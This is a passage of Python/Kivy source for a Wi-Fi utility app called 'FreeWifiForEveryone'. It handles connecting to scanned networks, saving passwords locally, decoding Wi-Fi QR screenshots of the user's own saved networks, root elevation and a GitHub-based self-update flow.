                    ssid,
                    pw,
                    security=str(network.get("security") or "WPA2"),
                    source="manual",
                )
                Toast.push("Saved password locally for %s" % ssid)
                if self._last_scan_rows:
                    self._render_scan_cards(self._last_scan_rows)

            SavePasswordModal(ssid, on_save=_save, initial_password=initial).open()

        def _connect() -> None:
            ssid_now = str(network.get("ssid") or "").strip()
            if not ssid_now or ssid_now == "<hidden>":
                Toast.push("Hidden network - save its password manually")
                return
            sec_now = str(network.get("security") or "WPA2")
            if sec_now.upper() in ("OPEN", "OWE"):
                self._pending_connect = (ssid_now, None, sec_now.upper())
                self.run_job("connect")
                return
            saved_now = self.engine.lookup_saved_credential(ssid_now)
            pw_now = str((saved_now or {}).get("password") or "")
            if pw_now:
                self._pending_connect = (ssid_now, pw_now, sec_now)
                self.run_job("connect")
                return

            def _save_and_connect(p: str) -> None:
                self.engine.save_local_credential(
                    ssid_now, p, security=sec_now, source="manual")
                self._pending_connect = (ssid_now, p, sec_now)
                self.run_job("connect")

            SavePasswordModal(ssid_now, on_save=_save_and_connect).open()

        def _smart_connect() -> None:
            ssid_now = str(network.get("ssid") or "").strip()
            if not ssid_now or ssid_now == "<hidden>":
                Toast.push("Hidden network - try SMART CONNECT with a name")
                return
            sec_now = str(network.get("security") or "WPA2")
            self._pending_connect = (ssid_now, None, sec_now)
            self._pending_bssid = str(network.get("bssid") or "")
            self.run_job("smartconnect")

        NetworkDetailsModal(
            network=network,
            saved_entry=saved,
            on_decode_qr=lambda: self.run_job("qr"),
            on_save_local=_open_save_modal,
            on_open_wifi=(self.engine.open_wifi_settings if IS_ANDROID else None),
            on_connect=_connect,
            on_smart_connect=_smart_connect,
        ).open()

    def _handle_qr_result(self, result: dict[str, Any]) -> None:
        if result.get("ok"):
            entry = result.get("entry") or {}
            self.grid.clear_widgets()
            self.grid.add_widget(CredentialCard(entry))
            self.count.text = "1 profile from QR"
            self.set_status("key decoded from screenshot")
            Toast.push("Wi-Fi key decoded")
            return

        status = result.get("status", "error")
        msg = str(result.get("message") or "Could not decode screenshot.")
        self.set_status("qr decode failed")
        if status == "permission" and IS_ANDROID:
            Modal("Permission needed", msg, AMBER,
                  extra=("GRANT PERMISSIONS", self.engine.request_permissions)).open()
        elif status == "no_screenshot":
            Modal("No screenshot", msg, AMBER,
                  extra=("HOW TO", self.show_qr_flow)).open()
        elif status == "not_wifi":
            Modal("Not a Wi-Fi QR", msg, MAGENTA).open()
        else:
            Modal("Decode failed", msg, AMBER,
                  extra=("HOW TO", self.show_qr_flow)).open()

    def _elevate(self) -> None:
        try:
            self.engine.elevate()
            app = App.get_running_app()
            if app is not None:
                Clock.schedule_once(lambda dt: app.stop(), 0.4)
        except Exception as exc:  # noqa: BLE001
            Modal("Elevation failed", str(exc), MAGENTA).open()

    def decode_latest(self) -> None:
        self.run_job("qr")

    def check_updates(self, silent: bool = False) -> None:
        if not silent:
            Toast.push("Checking for updates...")

        def _worker() -> None:
            try:
                info = self.engine.check_for_update()
            except Exception as exc:  # noqa: BLE001
                info = {"ok": False, "available": False, "message": str(exc)}
            finally:
                self.engine._jnius_detach()
            Clock.schedule_once(lambda dt, res=info: self._on_update_checked(res, silent))

        threading.Thread(target=_worker, daemon=True).start()

    def _on_update_checked(self, info: dict[str, Any], silent: bool) -> None:
        try:
            if not info.get("ok"):
                if not silent:
                    Modal(
                        "Update check failed",
                        str(info.get("message") or "Could not reach GitHub."),
                        AMBER,
                    ).open()
                return

            if not info.get("available"):
                if not silent:
                    Toast.push("Up to date (v%s)" % APP_VERSION)
                return

            self._pending_update = info
            latest = str(info.get("latest") or "")
            self.btn_update.text = "UPDATE"
            self.btn_update.accent = LIME
            notes = str(info.get("notes") or "").strip()
            body = "New version %s is available (installed: v%s)." % (latest, APP_VERSION)
            if info.get("asset_name"):
                body += "\nPackage: %s" % info["asset_name"]
            if notes:
                body += "\n\n%s" % notes[:420]
            Modal(
                "Update available",
                body,
                LIME,
                extra=("UPDATE NOW", lambda: self.start_update(info)),
            ).open()
        except Exception as exc:  # noqa: BLE001
            if not silent:
                Modal("Update error", str(exc), MAGENTA).open()

    def start_update(self, info: dict[str, Any]) -> None:
        if self._busy:
            Toast.push("Busy — retry once current action finishes")
            return
        self._busy = True
        for button in (self.btn_scan, self.btn_creds, self.btn_qr, self.btn_root, self.btn_update):
            button.disabled = True
        self.spinner.opacity = 1
        self.spinner.start()
        self.set_status("downloading update...")

        def _worker() -> None:
            try:
                res = self.engine.install_update(info)
            except Exception as exc:  # noqa: BLE001
                res = {
                    "ok": False,
                    "status": "error",
                    "message": str(exc),
                    "fallback_url": info.get("download_url") or info.get("release_url"),
                }
            finally:
                self.engine._jnius_detach()
            Clock.schedule_once(lambda dt, r=res: self._on_update_finished(r, info))

        threading.Thread(target=_worker, daemon=True).start()

    def _on_update_finished(
        self, res: dict[str, Any], info: dict[str, Any]
    ) -> None:
        self._busy = False
        for button in (self.btn_scan, self.btn_creds, self.btn_qr, self.btn_root, self.btn_update):
            button.disabled = False
        self.spinner.stop()
        self.spinner.opacity = 0

        try:
            status = str(res.get("status") or "")
            msg = str(res.get("message") or "")
            if res.get("ok"):
                if status == "restarting":
                    self.set_status("restarting to apply update...")
                    Toast.push(msg or "Restarting to apply update...")
                    app = App.get_running_app()
                    if app is not None:
                        Clock.schedule_once(lambda dt: app.stop(), 0.5)
                elif status == "installer_launched":
                    self.set_status("confirm Android install prompt")
                    Toast.push("Tap Update on the Android prompt")
                else:
                    self.set_status("update ready")
                    Toast.push(msg or "Update opened")
                return

            self.set_status("update paused")
            if status == "need_perm":
                Modal(
                    "Allow app installs",
                    msg,
                    AMBER,
                    extra=("RETRY UPDATE", lambda: self.start_update(info)),
                ).open()
            else:
                fallback = str(res.get("fallback_url") or info.get("release_url") or RELEASES_URL)
                Modal(
                    "Update failed",
                    msg or "Could not apply update automatically.",
                    MAGENTA,
                    extra=("OPEN IN BROWSER", lambda: self.engine.open_url(fallback)),
                ).open()
        except Exception as exc:  # noqa: BLE001
            Modal("Update error", str(exc), MAGENTA).open()

    def show_qr_flow(self) -> None:
        Modal("Read a key without root",
              "1. Settings > Network > Internet.\n"
              "2. Tap the gear beside the saved network.\n"
              "3. Tap SHARE, authenticate.\n"
              "4. Screenshot the QR (Power + Volume Down).\n"
              "5. Return here and tap DECODE SCREENSHOT.\n\n"
              "The QR encodes WIFI:T:WPA;S:<ssid>;P:<key>;;",
              AMBER).open()

    def set_status(self, text: str) -> None:
        self.status.text = text


class XPTApp(App):
    """Entry point."""

    title = "FreeWifiForEveryone (FWFE1)"

    def build(self) -> XPTRoot:
        return XPTRoot(WiFiEngine())


if __name__ == "__main__":
    XPTApp().run()
